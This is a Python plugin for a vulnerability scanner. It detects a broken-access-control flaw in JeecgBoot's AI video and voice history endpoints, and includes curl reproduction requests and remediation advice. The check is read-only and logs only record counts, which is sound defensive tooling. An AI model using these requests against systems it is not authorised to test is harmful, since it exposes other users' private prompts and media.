# -*- coding: utf-8 -*-
"""CVE-2026-108672：JeecgBoot AI 视频/语音生成历史越权读取

漏洞
====
JeecgBoot ≤3.9.5 的 `/airag/video/listByUser` 与 `/airag/voice/listByUser`
按请求里的 `userId` 返回生成历史，不校验调用者与该用户的关系：
任意已登录低权账号可读取他人的生成提示词、任务 ID、音频/视频 URL。

安全边界
========
只发 GET；证据只记录历史记录条数，不输出 prompt、taskId、audio/video URL 值。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from core.lowpriv import resolve_surface_account
from lib.colors import no, ok
from lib.jeecg_auth import login_token
from lib.output import emit
from plugins.base import PluginBase

PATHS = ("/airag/video/listByUser", "/airag/voice/listByUser")
PREFIXES = ("/jeecg-boot", "")
HISTORY_FIELDS = ("prompt", "taskId", "videoUrl", "audioUrl", "coverUrl", "voiceName")
DENIED_HINTS = ("没有权限", "未登录", "请登录", "unauthorized", "forbidden")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    body = _parse_json(getattr(resp, "text", ""))
    if isinstance(body, dict) and body.get("code") in (401, 403, 510):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


def _body(resp):
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if not isinstance(body, dict):
        return None
    if body.get("code") not in (0, 200, None):
        return None
    return body


def _records(body):
    data = body.get("result") if "result" in body else body.get("data")
    if isinstance(data, dict):
        for key in ("records", "list", "rows", "items"):
            if isinstance(data.get(key), list):
                data = data[key]
                break
    if not isinstance(data, list):
        return []
    return [x for x in data if isinstance(x, dict)]


def _history_hit(url: str, body) -> ScanResult | None:
    rows = _records(body)
    if not rows:
        return None
    fields = sorted({key for row in rows for key in HISTORY_FIELDS if row.get(key) not in (None, "", [], {})})
    evidence = f"低权账号读取 AI 生成历史 {len(rows)} 条（字段值未输出）"
    if fields:
        evidence += "；字段：" + "、".join(fields)
    return ScanResult(
        kind="vuln",
        name=JeecgAiragHistoryReadPlugin.name,
        severity=JeecgAiragHistoryReadPlugin.severity,
        status=STATUS_CONFIRMED,
        url=url,
        evidence=evidence,
        fix=JeecgAiragHistoryReadPlugin.fix,
        extra={
            "vuln_type": "auth",
            "plugin_name": "jeecg_airag_history_read",
            "cve": "CVE-2026-108672",
            "count": len(rows),
            "fields": fields,
        },
    )


class JeecgAiragHistoryReadPlugin(PluginBase):
    name = "JeecgBoot AI 生成历史越权"
    cve = "CVE-2026-108672"
    cve_published = "2026-10-10"
    source = "NVD"
    severity = "medium"
    category = "vuln"
    affected_versions = "<=3.9.5"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.9.5 的 /airag/video/listByUser 与 /airag/voice/listByUser 不校验 "
        "userId 归属，低权账号可读取他人 AI 视频/语音生成历史（CVE-2026-108672）"
    )
    fix = "升级 JeecgBoot 至 3.9.6+；listByUser 绑定当前登录用户，忽略客户端传入的 userId"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.6+\n"
        "【代码修复】VideoGenerationController/VoiceController 的 listByUser 从登录态取 userId，\n"
        "  不接受客户端传入；补充资源归属校验\n"
        "【最小化】历史接口只返回必要元数据，音频/视频 URL 使用短期签名\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 低权账号读取他人生成历史（只读）：\n"
        'curl -i "http://target/jeecg-boot/airag/video/listByUser?userId=1" -H "X-Access-Token: <低权 token>"\n'
        'curl -i "http://target/jeecg-boot/airag/voice/listByUser?userId=1" -H "X-Access-Token: <低权 token>"\n'
        "# 预期（漏洞版）：200 + result 列表含 prompt/taskId/audioUrl\n"
        '# 预期（修复版）：200 + {"code":510,"message":"没有权限"} 或 401/403'
    )

    def verify(self, target, session):
        last_url = join_url(target, PATHS[0])
        account = resolve_surface_account(session)
        saw_wall = False

        for prefix in PREFIXES:
            for path in PATHS:
                url = join_url(target, f"{prefix}{path}")
                last_url = url
                resp = self._raw(session, target, f"{prefix}{path}", {"userId": "1"})
                if resp is None:
                    continue
                body = _body(resp)
                if body is not None:
                    hit = _history_hit(url, body)
                    if hit:
                        emit(ok("存在 JeecgBoot AI 生成历史越权（未登录）"))
                        return hit
                if _is_denied(resp):
                    saw_wall = True
                    break
            if saw_wall:
                break

        if not saw_wall:
            emit(no("JeecgBoot AI 生成历史越权（未发现接口）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="未发现可识别的 AI 历史接口（可能已修复/路径不同），无法判定",
                unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
            )
        if not account:
            emit(no("JeecgBoot AI 生成历史越权（缺少低权账号）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="接口要求登录；未提供 --surface-account 低权账号，无法安全验证",
                unknown_reason=UnknownReason.NO_LOWPRIV.value,
            )

        token, _ = login_token(session, target, account[0], account[1])
        if not token:
            emit(no("JeecgBoot AI 生成历史越权（低权登录失败）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="低权账号登录失败，无法验证",
                unknown_reason=UnknownReason.AUTH_WALL.value,
            )
        headers = {"X-Access-Token": token}

        for prefix in PREFIXES:
            for path in PATHS:
                url = join_url(target, f"{prefix}{path}")
                last_url = url
                resp = self._raw(session, target, f"{prefix}{path}", {"userId": "1"}, headers)
                if resp is None:
                    continue
                if _is_denied(resp):
                    continue
                body = _body(resp)
                if body is None:
                    continue
                hit = _history_hit(url, body)
                if hit:
                    emit(ok("存在 JeecgBoot AI 生成历史越权（低权账号）"))
                    return hit
        emit(no("不存在 JeecgBoot AI 生成历史越权"))
        return ScanResult(
            kind="vuln",
            name=self.name,
            status=STATUS_SAFE,
            url=last_url,
            evidence="低权账号访问 AI 视频/语音历史接口未返回记录（401/403/code 510 或空列表）",
        )

    @staticmethod
    def _raw(session, target, path, params, headers=None):
        try:
            return session.get(join_url(target, path), params=params, headers=headers or None)
        except Exception:
            return None
